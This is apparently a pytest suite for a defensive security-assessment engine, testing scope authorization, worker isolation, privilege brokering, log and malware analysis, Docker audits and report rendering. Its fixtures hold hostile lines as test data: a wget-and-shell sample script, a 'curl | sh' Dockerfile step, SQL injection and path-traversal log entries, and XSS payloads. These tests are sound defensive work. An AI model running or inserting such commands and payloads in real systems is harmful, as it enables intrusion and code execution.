"""Modules, engine (queue, timeouts, isolation, scope gate, elevation brokering) and reports. Network modules run against the
local lab (127.0.0.1 only). nmap-dependent assertions run only when nmap is genuinely available."""
import asyncio
import json
import os
import stat
import threading
import time
from pathlib import Path

import pytest

from nexus.lab import Lab
from nexus.platform import report as prep
from nexus.platform.engine import AuthorizationError, PlatformEngine
from nexus.platform.modules._net import parse_nmap_xml
from nexus.platform.modules.docker import audit_compose, audit_dockerfile, audit_inspect
from nexus.platform.modules.files import audit_policy_dict, identify_hash
from nexus.platform.plugin import Module, ModuleOutput, ModuleRegistry, PathPolicy, default_registry, finding
from nexus.platform.privilege import PrivilegeManager
from nexus.platform.registry import ToolRegistry
from nexus.scope import Scope

NMAP = ToolRegistry().verify("nmap").available


@pytest.fixture(scope="module")
def lab():
    box, ready, stop = [], threading.Event(), threading.Event()

    async def main():
        async with Lab() as l:
            box.append(l)
            ready.set()
            while not stop.is_set():
                await asyncio.sleep(0.05)
    th = threading.Thread(target=lambda: asyncio.run(main()), daemon=True)
    th.start()
    assert ready.wait(10)
    yield box[0]
    stop.set()
    th.join(5)


@pytest.fixture()
def eng(tmp_path):
    log = []
    e = PlatformEngine(policy=PathPolicy([str(tmp_path)], True), audit=lambda a, t, d: log.append((a, t, d)), workers=2)
    e.log = log
    yield e
    e.shutdown()


def run(eng, module, targets, scope=None, **opts):
    r = eng.submit(module, targets, scope, opts, "tester")
    eng.wait(r.id, 120)
    return r


def rules(r):
    return {f["rule_id"] for f in r.result["findings"]}


def test_fifteen_modules_registered_and_described():
    reg = default_registry()
    assert len(reg.ids()) == 15 and not reg.load_errors
    for d in reg.describe_all():
        assert d["name"] and d["name_ar"] and d["kind"] in ("network", "host", "file")


# ------------------------------------------------------------------ scope gate / authorization
def test_out_of_scope_target_refused_before_queue(eng):
    sc = Scope.from_rules(["127.0.0.1"])
    with pytest.raises(AuthorizationError, match="out of scope"):
        eng.submit("port_scan", ["8.8.8.8"], sc, {}, "t")
    assert eng.runs == {}
    assert any(a == "platform.run.refused" for a, _, _ in eng.log)


def test_network_module_without_scope_refused(eng):
    with pytest.raises(AuthorizationError, match="scope"):
        eng.submit("port_scan", ["127.0.0.1"], None, {}, "t")


def test_public_ip_needs_explicit_allow_public(eng):
    with pytest.raises(AuthorizationError, match="public"):
        eng.submit("network_discovery", ["93.184.216.34"], Scope.from_rules(["93.184.216.34"]), {}, "t")


def test_exclusion_wins(eng):
    with pytest.raises(AuthorizationError, match="excluded"):
        eng.submit("port_scan", ["127.0.0.1"], Scope.from_rules(["127.0.0.0/24"], ["127.0.0.1"]), {}, "t")


def test_worker_rechecks_scope_independently(tmp_path):
    """Bypass the parent's authorize() on purpose: the isolated worker must still refuse."""
    e = PlatformEngine(policy=PathPolicy([str(tmp_path)]), workers=1)
    e.authorize = lambda *a, **k: None
    r = e.submit("port_scan", ["8.8.8.8"], Scope.from_rules(["127.0.0.1"]), {}, "t")
    e.wait(r.id, 60)
    e.shutdown()
    assert r.status == "refused" and "authorization refused" in r.error


def test_file_outside_allowed_root_refused(eng, tmp_path):
    with pytest.raises(AuthorizationError, match="outside the allowed roots"):
        eng.submit("malware_static", ["/etc/hostname"], None, {}, "t")
    link = tmp_path / "evil"
    link.symlink_to("/etc/hostname")
    with pytest.raises(AuthorizationError, match="outside"):
        eng.submit("malware_static", [str(link)], None, {}, "t")


def test_host_audit_needs_operator_optin(tmp_path):
    e = PlatformEngine(policy=PathPolicy([str(tmp_path)], False), workers=1)
    with pytest.raises(AuthorizationError, match="NEXUS_ALLOW_HOST_AUDIT"):
        e.submit("linux_audit", [], None, {}, "t")
    e.shutdown()


# ------------------------------------------------------------------ network modules on the lab
def test_port_scan_finds_lab_ports(eng, lab):
    ports = ",".join(str(p) for p in lab.truth)
    r = run(eng, "port_scan", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=ports)
    assert r.status == "completed", r.error
    opens = {p["port"] for p in r.result["data"]["results"]["127.0.0.1"] if p["state"] == "open"}
    assert opens == {p for p, t in lab.truth.items() if t["state"] == "open"}
    assert r.result["backend"].startswith("nmap") == NMAP
    if NMAP:
        assert "nmap" in r.result["tools_actually_used"]
        assert any(t["name"] == "nmap" and t["version"] for t in r.result["tools"])


def test_service_enum_identifies_lab_services(eng, lab):
    ports = ",".join(str(p) for p in lab.truth)
    r = run(eng, "service_enum", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=ports)
    assert r.status == "completed", r.error
    names = {s["port"]: s["name"] for s in r.result["data"]["services"]["127.0.0.1"]}
    ssh = [p for p, t in lab.truth.items() if t.get("service") == "ssh"][0]
    assert names[ssh] == "ssh"
    if NMAP:
        assert any(f["rule_id"].startswith("ver.") or f["rule_id"].startswith("svc.") for f in r.result["findings"])


def test_discovery_marks_loopback_alive(eng, lab):
    r = run(eng, "network_discovery", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), probe_timeout=1.0)
    assert r.status == "completed", r.error
    assert r.result["data"]["hosts"][0]["alive"] is True


def test_http_headers_grades_lab_http(eng, lab):
    r = run(eng, "http_headers", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=str(lab.ports["http"]))
    assert r.status == "completed", r.error
    ep = r.result["data"]["endpoints"]
    assert ep and ep[0]["grade"] in "ABCDF" and r.result["findings"]


def test_tls_analysis_finds_self_signed(eng, lab):
    r = run(eng, "tls_analysis", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=str(lab.ports["https"]))
    assert r.status == "completed", r.error
    assert r.result["data"]["endpoints"], r.result["notes"]
    assert any("self" in f["title"].lower() or "trust" in f["title"].lower() or "certificate" in f["title"].lower() for f in r.result["findings"])
    if ToolRegistry().verify("openssl").available:
        assert "openssl" in r.result["tools_actually_used"]


def test_web_assessment_runs(eng, lab):
    r = run(eng, "web_assessment", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=f"{lab.ports['http']},{lab.ports['https']}")
    assert r.status == "completed", r.error
    assert r.result["data"]["endpoints"]


def test_vuln_assessment_flags_vulnerable_lab_versions(eng, lab):
    r = run(eng, "vuln_assessment", ["127.0.0.1"], Scope.from_rules(["127.0.0.1"]), ports=lab.port_spec, policy="quick")
    assert r.status == "completed", r.error
    ids = rules(r)
    assert "ver.vsftpd.2_3_4" in ids
    assert all(f["verification"] == "inferred" for f in r.result["findings"] if f["rule_id"].startswith("ver."))
    assert any("inferred" in w for w in r.result["warnings"])


def test_dns_and_subdomain_need_domain_names(eng):
    with pytest.raises(AuthorizationError):
        eng.submit("subdomain_enum", ["10.0.0.1"], Scope.from_rules(["*.example.com"]), {}, "t")
    with pytest.raises(AuthorizationError, match="out of scope"):
        eng.submit("subdomain_enum", ["evil.org"], Scope.from_rules(["example.com", "*.example.com"]), {}, "t")


def test_parse_nmap_xml_and_malformed():
    xml = ('<?xml version="1.0"?><nmaprun args="nmap" version="7.94"><host><status state="up" reason="syn-ack"/><address addr="10.0.0.5" addrtype="ipv4"/>'
           '<address addr="AA:BB:CC:00:11:22" addrtype="mac" vendor="Acme"/><hostnames><hostname name="h.lab"/></hostnames><ports>'
           '<port protocol="tcp" portid="22"><state state="open" reason="syn-ack"/><service name="ssh" product="OpenSSH" version="8.9" method="probed"><cpe>cpe:/a:x</cpe></service></port>'
           '</ports></host><runstats><finished elapsed="1.5" summary="done"/></runstats></nmaprun>')
    d = parse_nmap_xml(xml)           # parser fixture test: input is hand-written, labelled as such
    h = d["hosts"][0]
    assert h["address"] == "10.0.0.5" and h["mac"] == "aa:bb:cc:00:11:22" and h["ports"][0]["product"] == "OpenSSH" and d["elapsed"] == 1.5
    with pytest.raises(ValueError):
        parse_nmap_xml("<html/>")
    with pytest.raises(ValueError):
        parse_nmap_xml("not xml")


# ------------------------------------------------------------------ file / host modules
def test_log_analysis_detects_bruteforce_and_compromise(eng, tmp_path):
    f = tmp_path / "auth.log"
    lines = [f"Dec 3 10:00:{i:02d} h sshd[1]: Failed password for root from 203.0.113.9 port 22 ssh2" for i in range(12)]
    lines += ["Dec 3 10:05:00 h sshd[1]: Accepted password for root from 203.0.113.9 port 22 ssh2",
              "Dec 3 10:06:00 h sudo:   mina : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls",
              "Dec 3 10:07:00 h sshd[1]: Failed password for bob from 198.51.100.7 port 22 ssh2"]
    f.write_text("\n".join(lines))
    r = run(eng, "log_analysis", [str(f)])
    assert r.status == "completed", r.error
    assert {"LOG-SSH-BRUTE", "LOG-SSH-COMPROMISE"} <= rules(r)
    assert "LOG-SUDO" not in rules(r)                 # routine sudo is summarised, not a finding (see tests/test_accuracy.py)
    brute = [x for x in r.result["findings"] if x["rule_id"] == "LOG-SSH-BRUTE"]
    assert len(brute) == 1 and "203.0.113.9" in brute[0]["title"]          # the single failure from .7 is not brute force


def test_log_analysis_web_patterns(eng, tmp_path):
    f = tmp_path / "access.log"
    f.write_text('1.2.3.4 - - [03/Dec/2026:10:00:00 +0000] "GET /index.php?id=1%20union%20select%201 HTTP/1.1" 200 5\n'
                 '1.2.3.4 - - [03/Dec/2026:10:00:01 +0000] "GET /../../etc/passwd HTTP/1.1" 404 5\n'
                 '1.2.3.4 - - [03/Dec/2026:10:00:02 +0000] "GET /.env HTTP/1.1" 404 5\n')
    r = run(eng, "log_analysis", [str(f)])
    assert {"LOG-WEB-SQLI", "LOG-WEB-TRAVERSAL"} <= rules(r)
    assert "LOG-WEB-SCANNER" not in rules(r)          # one 404 on /.env is noise, not a scanner
    assert any(x["rule_id"] == "LOG-WEB-SCANNER" for x in r.result["suppressed"])


def test_malware_static_never_executes_and_reports_indicators(eng, tmp_path):
    marker = tmp_path / "executed.flag"
    f = tmp_path / "sample.sh"
    f.write_text(f"#!/bin/sh\ntouch {marker}\nwget http://198.51.100.1/x.sh\n/bin/sh -c id\n")
    f.chmod(0o755)
    r = run(eng, "malware_static", [str(f)])
    assert r.status == "completed", r.error
    assert not marker.exists(), "static analysis must never execute the sample"
    d = r.result["data"]["files"][0]
    import hashlib
    assert d["sha256"] == hashlib.sha256(f.read_bytes()).hexdigest() and d["type"].startswith("Script")
    assert "198.51.100.1" in d["ips"]
    assert {"MAL-STR-DOWNLOAD", "MAL-STR-SHELL"} <= rules(r)
    assert any("not prove" in w or "does not prove" in w for w in r.result["warnings"])


def test_malware_static_entropy_and_pe_header(eng, tmp_path):
    f = tmp_path / "packed.bin"
    f.write_bytes(b"MZ" + os.urandom(20000))
    r = run(eng, "malware_static", [str(f)])
    assert "MAL-ENTROPY" in rules(r) and r.result["data"]["files"][0]["entropy"] > 7.5


def test_hash_analysis_verify_and_identify(eng, tmp_path):
    import hashlib
    f = tmp_path / "a.bin"
    f.write_bytes(b"hello")
    good = hashlib.sha256(b"hello").hexdigest()
    r = run(eng, "hash_analysis", [str(f)], expected={"a.bin": good}, hashes=["5f4dcc3b5aa765d61d8327deb882cf99", "$2b$12$" + "a" * 53, "zzz"])
    ids = rules(r)
    assert "HASH-OK" in ids and "HASH-WEAK" in ids and "HASH-MISMATCH" not in ids
    r = run(eng, "hash_analysis", [str(f)], expected={"a.bin": "0" * 64})
    assert "HASH-MISMATCH" in rules(r)
    assert identify_hash("$6$salt$abc")["type"] == ["SHA-512-crypt"] and identify_hash("nothex")["kind"] == "unknown"
    assert identify_hash("$1$x$y")["weak"] is True


def test_password_policy_audit(eng, tmp_path):
    r = run(eng, "password_policy", [], policy={"min_length": 6, "mfa": False, "storage": "md5"})
    assert {"PWP-LEN", "PWP-BLOCK", "PWP-MFA", "PWP-LOCK", "PWP-STORE"} <= rules(r)
    good = audit_policy_dict({"min_length": 14, "blocklist": True, "mfa": True, "lockout_threshold": 5, "storage": "argon2id"}, "p")
    assert good == []
    ld = tmp_path / "login.defs"
    ld.write_text("ENCRYPT_METHOD MD5\nPASS_MAX_DAYS 99999\n")
    r = run(eng, "password_policy", [str(ld)])
    assert "PWP-LD-HASH" in rules(r)
    with pytest.raises(AuthorizationError):
        eng.submit("password_policy", [], None, {}, "t")


def test_docker_static_audit_rules():
    df = audit_dockerfile("FROM python\nENV API_KEY=abc123\nADD http://x.test/a.tgz /a\nRUN curl http://x.test/i.sh | sh\nRUN chmod 777 /app\n", "Dockerfile")
    ids = {f.rule_id for f in df}
    assert {"DKR-LATEST", "DKR-SECRET", "DKR-ADD-URL", "DKR-PIPE-SH", "DKR-CHMOD777", "DKR-ROOT", "DKR-HEALTH"} <= ids
    assert "abc123" not in json.dumps([f.evidence[0].data for f in df if f.rule_id == "DKR-SECRET"])
    good = audit_dockerfile("FROM python:3.12-slim\nUSER app\nHEALTHCHECK CMD true\n", "Dockerfile")
    assert not [f for f in good if f.severity in ("high", "critical")]
    dc = audit_compose("services:\n  web:\n    image: nginx\n    privileged: true\n    network_mode: host\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n    environment:\n      DB_PASSWORD: hunter2\n", "docker-compose.yml")
    assert {"DKR-PRIV", "DKR-SOCK", "DKR-NETHOST", "DKR-ENV-SECRET", "DKR-LATEST"} <= {f.rule_id for f in dc}


def test_docker_compose_of_this_repo_has_no_critical():
    p = Path(__file__).resolve().parents[1] / "docker-compose.yml"
    fs = audit_compose(p.read_text(), p.name)
    assert not [f for f in fs if f.severity in ("critical", "high")], [(f.rule_id, f.title) for f in fs]
    d = Path(__file__).resolve().parents[1] / "Dockerfile"
    assert not [f for f in audit_dockerfile(d.read_text(), "Dockerfile") if f.severity in ("critical", "high")]


def test_docker_live_parser_on_inspect_fixture():
    """Fixture-based: no Docker daemon exists where these tests run. Verifies the parser only."""
    fs = audit_inspect([{"Name": "/c1", "HostConfig": {"Privileged": True, "NetworkMode": "host"}, "Mounts": [{"Source": "/var/run/docker.sock", "Destination": "/s"}], "Config": {}}])
    assert {f.rule_id for f in fs} == {"DKR-LIVE-PRIV", "DKR-LIVE-SOCK", "DKR-LIVE-NETHOST", "DKR-LIVE-ROOT"}


def test_docker_audit_module_static_and_live_unavailable(eng, tmp_path):
    f = tmp_path / "Dockerfile"
    f.write_text("FROM ubuntu\nRUN echo hi\n")
    r = run(eng, "docker_audit", [str(f)])
    assert r.status == "completed" and "DKR-ROOT" in rules(r)
    if not ToolRegistry().verify("docker").available:
        r = run(eng, "docker_audit", [str(f)], live=True)
        assert any("live Docker audit skipped" in w for w in r.result["warnings"])


def test_linux_audit_on_fake_rootfs(eng, tmp_path):
    root = tmp_path / "rootfs"
    (root / "etc/ssh").mkdir(parents=True)
    (root / "etc/ssh/sshd_config").write_text("PermitRootLogin yes\nPermitEmptyPasswords yes\nPasswordAuthentication yes\n")
    (root / "etc/passwd").write_text("root:x:0:0::/root:/bin/sh\ntoor:x:0:0::/:/bin/sh\n")
    (root / "etc/conf").write_text("x")
    (root / "etc/conf").chmod(0o666)
    r = run(eng, "linux_audit", [], rootfs=str(root))
    assert r.status == "completed", r.error
    assert {"LIN-SSH-ROOT", "LIN-SSH-EMPTYPW", "LIN-UID0", "LIN-WW-ETC", "LIN-SSH-PWAUTH"} <= rules(r)


def test_linux_audit_live_host_runs_and_reports_skips(eng):
    r = run(eng, "linux_audit", [])
    assert r.status == "completed", r.error
    assert "skipped_checks" in r.result["data"]
    if os.geteuid() != 0:
        assert any("shadow" in w for w in r.result["warnings"])


# ------------------------------------------------------------------ engine behaviour
class _Slow(Module):
    id, name, name_ar, kind = "slow_test", "Slow", "بطيء", "file"
    async def run(self, ctx):
        await asyncio.sleep(60)
        return ModuleOutput()


class _Crash(Module):
    id, name, name_ar, kind = "crash_test", "Crash", "انهيار", "file"
    async def run(self, ctx):
        os._exit(7)


class _Boom(Module):
    id, name, name_ar, kind = "boom_test", "Boom", "خطأ", "file"
    async def run(self, ctx):
        raise RuntimeError("module bug")


class _Elev(Module):
    id, name, name_ar, kind, tools = "elev_test", "Elev", "رفع", "file", ["file"]
    async def run(self, ctx):
        res = ctx.elevated("file", ["--version"], "unit test: elevated version probe")
        o = ModuleOutput()
        o.data = {"elev": {k: res.get(k) for k in ("ok", "error")}}
        return o


class _Env(Module):
    id, name, name_ar, kind = "env_test", "Env", "بيئة", "file"
    async def run(self, ctx):
        import os
        o = ModuleOutput()
        o.data = {"secret": os.environ.get("NEXUS_SECRET", "absent"), "sid": os.getsid(0) == os.getpid(), "pid": os.getpid(), "home": os.environ.get("HOME")}
        return o


@pytest.fixture()
def plugin_dir(tmp_path):
    d = tmp_path / "plugins"
    d.mkdir()
    (d / "p.py").write_text("from nexus.platform.tests_support import MODULES\n")
    return d


def _engine_with(tmp_path, *classes, **kw):
    reg = default_registry()
    for c in classes:
        reg.register(c)
    # the isolated worker re-creates the registry, so extra modules are delivered through a plugin dir
    d = tmp_path / "plug"
    d.mkdir(exist_ok=True)
    d.chmod(0o755)
    import inspect
    src = "from nexus.platform.plugin import Module, ModuleOutput\nimport asyncio, os\n" + "\n".join(inspect.getsource(c) for c in classes) + \
          "\nMODULES = [" + ",".join(c.__name__ for c in classes) + "]\n"
    (d / "extra.py").write_text(src)
    return PlatformEngine(policy=PathPolicy([str(tmp_path)], True), plugin_dir=str(d), workers=2, **kw)


def test_module_timeout_kills_worker(tmp_path):
    e = _engine_with(tmp_path, _Slow)
    t0 = time.monotonic()
    r = e.submit("slow_test", [str(tmp_path)] if False else [], None, {"timeout_total": 2}, "t") if False else None
    f = tmp_path / "x.txt"
    f.write_text("x")
    r = e.submit("slow_test", [str(f)], None, {"timeout_total": 2}, "t")
    e.wait(r.id, 60)
    e.shutdown()
    assert r.status == "timeout" and time.monotonic() - t0 < 40


def test_worker_crash_is_contained(tmp_path):
    e = _engine_with(tmp_path, _Crash, _Boom)
    f = tmp_path / "x.txt"
    f.write_text("x")
    r1 = e.submit("crash_test", [str(f)], None, {}, "t")
    r2 = e.submit("boom_test", [str(f)], None, {}, "t")
    e.wait(r1.id, 60)
    e.wait(r2.id, 60)
    # the engine is still healthy after both
    r3 = e.submit("hash_analysis", [str(f)], None, {}, "t")
    e.wait(r3.id, 60)
    e.shutdown()
    assert r1.status == "failed" and "worker died" in r1.error
    assert r2.status == "failed" and "module bug" in r2.error
    assert r3.status == "completed"


def test_cancel_kills_running_module(tmp_path):
    e = _engine_with(tmp_path, _Slow)
    f = tmp_path / "x.txt"
    f.write_text("x")
    r = e.submit("slow_test", [str(f)], None, {}, "t")
    for _ in range(100):
        if r.status == "running" and r._proc:
            break
        time.sleep(0.1)
    pid = r._proc.pid
    assert e.cancel(r.id, "tester")
    e.wait(r.id, 30)
    e.shutdown()
    assert r.status == "cancelled"
    with pytest.raises(ProcessLookupError):
        os.kill(pid, 0)


def test_process_isolation_worker_has_scrubbed_env_and_own_session(tmp_path):
    os.environ["NEXUS_SECRET"] = "x" * 40
    try:
        e = _engine_with(tmp_path, _Env)
        f = tmp_path / "x.txt"
        f.write_text("x")
        r = e.submit("env_test", [str(f)], None, {}, "t")
        e.wait(r.id, 60)
        e.shutdown()
    finally:
        del os.environ["NEXUS_SECRET"]
    assert r.status == "completed", r.error
    d = r.result["data"]
    assert d["secret"] == "absent" and d["sid"] is True and d["pid"] != os.getpid() and d["home"].startswith("/tmp/nexus-run-")


def test_priority_queue_runs_high_priority_first(tmp_path):
    e = PlatformEngine(policy=PathPolicy([str(tmp_path)]), workers=1)
    f = tmp_path / "x.txt"
    f.write_text("x")
    e._stop.set()                                  # park workers while we enqueue
    time.sleep(0.8)
    e._stop.clear()
    low = e.submit("hash_analysis", [str(f)], None, {}, "t", priority=9)
    high = e.submit("hash_analysis", [str(f)], None, {}, "t", priority=1)
    order = [e._q.queue[0][2]] if e._q.queue else []
    assert order == [high.id]
    e.shutdown()


def test_queue_full_is_reported(tmp_path):
    e = PlatformEngine(policy=PathPolicy([str(tmp_path)]), workers=1, max_queue=1)
    e._stop.set()
    time.sleep(0.8)
    f = tmp_path / "x.txt"
    f.write_text("x")
    e.submit("hash_analysis", [str(f)], None, {}, "t")
    with pytest.raises(AuthorizationError, match="queue is full"):
        e.submit("hash_analysis", [str(f)], None, {}, "t")


def test_elevation_brokering_denied_and_approved(tmp_path):
    log = []
    priv = PrivilegeManager(lambda a, t, d: log.append(a), mode="admin", probe_sudo=False)
    e = _engine_with(tmp_path, _Elev, privilege=priv, audit=lambda a, t, d: log.append(a))
    f = tmp_path / "x.txt"
    f.write_text("x")
    r = e.submit("elev_test", [str(f)], None, {}, "alice")
    for _ in range(100):
        if priv.pending():
            break
        time.sleep(0.1)
    ap = priv.pending()[0]
    assert r.status == "awaiting_approval" and ap["tool"] == "file" and ap["argv"][0].endswith("/file")
    priv.decide(ap["id"], False, "bob", True)
    e.wait(r.id, 60)
    assert r.status == "completed" and r.result["data"]["elev"]["ok"] is False and "denied" in r.result["data"]["elev"]["error"]
    assert "privilege.request" in log and "privilege.denied" in log
    e.shutdown()


def test_elevation_refused_for_unregistered_binary(tmp_path):
    priv = PrivilegeManager(mode="admin", probe_sudo=False)
    e = PlatformEngine(privilege=priv, policy=PathPolicy([str(tmp_path)]), workers=1)
    from nexus.platform.engine import Run
    run_ = Run("r1", "x", [], {}, None, "alice")
    ans = e._handle_elevation(run_, {"tool": "file", "argv": ["/bin/sh", "-c", "id"], "reason": "evil attempt to run a shell"})
    assert ans["ok"] is False and "verified registered tools" in ans["error"]
    e.shutdown()


def test_audit_trail_for_runs(eng, tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("x")
    r = run(eng, "hash_analysis", [str(f)])
    acts = [a for a, t, d in eng.log if t == r.id]
    assert acts == ["platform.run.queued", "platform.run.finished"]


def test_result_digest_is_reproducible(eng, tmp_path):
    f = tmp_path / "log"
    f.write_text("\n".join(f"Failed password for root from 9.9.9.9 port {i}" for i in range(20)))
    a, b = run(eng, "log_analysis", [str(f)]), run(eng, "log_analysis", [str(f)])
    assert a.result["digest"] == b.result["digest"] and a.result["digest"]


def test_plugin_dir_refuses_world_writable(tmp_path):
    d = tmp_path / "pl"
    d.mkdir()
    (d / "x.py").write_text("MODULES=[]\n")
    d.chmod(0o777)
    reg = ModuleRegistry()
    reg.load_plugin_dir(str(d))
    assert reg.load_errors and "writable" in reg.load_errors[0]


def test_plugin_registration_rules():
    reg = ModuleRegistry()

    class Bad(Module):
        id = ""
    with pytest.raises(ValueError):
        reg.register(Bad)

    class Old(Module):
        id, api_version = "old", 99
    with pytest.raises(ValueError, match="plugin API"):
        reg.register(Old)


# ------------------------------------------------------------------ reports
def _sample_result(eng, tmp_path):
    f = tmp_path / "auth.log"
    f.write_text("\n".join(f"Failed password for root from 203.0.113.9 port {i}" for i in range(15)))
    return run(eng, "log_analysis", [str(f)]).result


@pytest.mark.parametrize("lang", ["en", "ar"])
def test_reports_json_html_pdf(eng, tmp_path, lang):
    res = _sample_result(eng, tmp_path)
    j = json.loads(prep.render(res, "json", lang, "RID1")[0])
    for k in ("test_name", "authorized_target", "tools", "duration_s", "findings", "severity", "errors", "warnings", "digest"):
        assert k in j
    assert j["report"]["recommendations"]
    h = prep.render(res, "html", lang, "RID1")[0].decode()
    assert "203.0.113.9" in h and ("dir='rtl'" in h) == (lang == "ar") and "RID1" in h
    pdf = prep.render(res, "pdf", lang, "RID1")[0]
    assert pdf.startswith(b"%PDF-") and len(pdf) > 3000
    with pytest.raises(ValueError):
        prep.render(res, "docx", lang)


def test_html_report_escapes_hostile_content():
    res = {"test_name": "<img src=x onerror=alert(1)>", "module": "m", "findings": [{"severity": "high", "title": "<script>alert(1)</script>", "asset": "<b>a</b>", "port": None,
           "confidence": "high", "verification": "observed", "description": "<script>x</script>", "remediation": "r", "evidence": [{"kind": "k", "data": "<script>e</script>", "source": "s", "collected_at": "t"}]}],
           "severity": {"high": 1}, "tools": [], "errors": ["<svg onload=1>"], "warnings": [], "notes": [], "authorized_target": {"targets": ["<x>"], "scope": None}}
    h = prep.to_html(res)
    assert "<script>" not in h and "<img src" not in h and "<svg" not in h


def test_unavailable_tools_listed_not_as_used(eng, tmp_path):
    res = _sample_result(eng, tmp_path)
    res["tools"] = [{"name": "lynis", "version": "", "state": "not_installed", "path": ""}]
    h = prep.to_html(res)
    assert "not used / unavailable" in h
